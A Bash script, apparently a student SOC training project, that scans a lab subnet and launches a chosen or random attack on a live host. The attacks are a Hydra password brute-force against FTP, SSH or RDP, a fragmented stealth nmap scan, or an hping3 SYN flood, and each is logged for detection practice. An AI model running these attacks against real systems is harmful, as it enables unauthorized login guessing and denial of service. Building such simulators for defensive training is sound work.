#!/bin/bash

# Project Name: Checker - SOC Analyst
# Project Code: NX220
# Student Name: Haim Biton
# Student ID: S6   
# Class Code: TMagen773647
# Lecturer Name: Eliran Berkovich

# Check whether the script is running with root privileges
root_check(){

    if [[ $EUID -ne 0 ]];  then 
        echo "run as root"
        exit 1
    fi

}

attack_hydra(){
    local ip="$1"
    local script_dir
    script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

    local userlist="/home/kali/users.lst"
    local wordlist="/home/kali/password.lst"

    [[ -f "$userlist" ]] || userlist="${script_dir}/users.lst"
    [[ -f "$userlist" ]] || userlist="/usr/share/wordlists/metasploit/unix_users.txt"

    [[ -f "$wordlist" ]] || wordlist="${script_dir}/password.lst"
    [[ -f "$wordlist" ]] || wordlist="/usr/share/wordlists/metasploit/unix_passwords.txt"

    local service=""
    local hydra_timeout="60s"

    if timeout 2 bash -c "echo > /dev/tcp/$ip/21" 2>/dev/null; then
        service="ftp"
    elif timeout 2 bash -c "echo > /dev/tcp/$ip/22" 2>/dev/null; then
        service="ssh"
    elif timeout 2 bash -c "echo > /dev/tcp/$ip/3389" 2>/dev/null; then
        service="rdp"
        hydra_timeout="90s"
    else
        echo "No FTP (21), SSH (22), or RDP (3389) port open on $ip"
        return 1
    fi

    echo "Using userlist: $userlist"
    echo "Using wordlist: $wordlist"
    echo "Running Hydra against $service://$ip (timeout: $hydra_timeout)..."

    timeout -k 5s "$hydra_timeout" hydra -L "$userlist" -P "$wordlist" -t 4 -f "${service}://${ip}"
    local rc=$?

    if [[ $rc -eq 124 ]]; then
        echo "Hydra timed out on $service://$ip (partial run completed within $hydra_timeout)."
    elif [[ $rc -ne 0 ]]; then
        echo "Hydra exited with status $rc on $service://$ip."
    fi
}


  


attack_nmap_scan(){
    local ip=$1

    timeout 60s nmap -sS -T5 -f $ip



}

attack_hping3(){

    local ip=$1

    timeout 10s hping3 --destport 80 --syn $ip





}

nmap_scan(){

    nmap -sn 192.168.159.0/24 | grep -oE "\b([0-9]{1,3}\.){3}[0-9]{1,3}\b"





}

# Record an event with its current date and time
log_event(){

    local attack_type="$1"
    local target_ip="$2"
    local timestamp
    timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    local log_file="/var/log/checker_soc.log"

    echo "[$timestamp] Attack: $attack_type | Target: $target_ip" >> "$log_file"

}

# Main function responsible for the user interface
main(){
    echo "checker soc attack project"
    echo " please select an attack"
    echo "1.hydra brute force"
    echo "2.nmap attack"
    echo "3.hping3 denial of service"
    echo "4.random attack"

    read -p $'choose an attack 1-4\n' un
    echo "you chose $un"

    # Validate user input and display an error if invalid
    if [[ ! $un =~ ^[1-4]$ ]]; then
        echo "invalid option"
        exit 1
    fi

    # Scan network and display available target IPs
    echo "Scanning live hosts on 192.168.159.0/24..."
    mapfile -t live_ips < <(nmap_scan)

    if [[ ${#live_ips[@]} -eq 0 ]]; then
        echo "No live hosts found"
        exit 1
    fi

    printf '%s\n' "${live_ips[@]}"

    # Choose target IP manually or randomly from discovered hosts
    read -p $'choose your target (or type r for random)\n' ip
    if [[ "$ip" == "r" ]]; then
        ip="${live_ips[$((RANDOM % ${#live_ips[@]}))]}"
        echo "random target selected: $ip"
    elif [[ ! $ip =~ ^(([0-9]{1,3}\.){3}[0-9]{1,3})$ ]]; then
        echo "invalid ip"
        exit 1
    fi

    local mode_note=""
    if [[ "$un" -eq 4 ]]; then
        un=$((RANDOM % 3 + 1))
        mode_note=" (random)"
        echo "random selected option: $un"
    fi

    case "$un" in
        1)
            echo "FTP brute-force attack against $ip using Hydra."
            log_event "hydra brute force${mode_note}" "$ip"
            attack_hydra "$ip"
            ;;
        2)
            echo "Stealth fragmented SYN scan against $ip using Nmap."
            log_event "nmap attack${mode_note}" "$ip"
            attack_nmap_scan "$ip"
            ;;
        3)
            echo "TCP SYN DoS test against $ip using hping3."
            log_event "hping3 denial of service${mode_note}" "$ip"
            attack_hping3 "$ip"
            ;;
        *)
            echo "you entered invalid option"
            exit 1
            ;;
    esac

    # Creative bonus: quick summary from /var/log/checker_soc.log
    if [[ -f /var/log/checker_soc.log ]]; then
        echo "--- SOC Log Summary ---"
        awk -F'Attack: | \\| Target:' '/Attack:/ {print $2}' /var/log/checker_soc.log | sort | uniq -c
    fi
}



root_check
main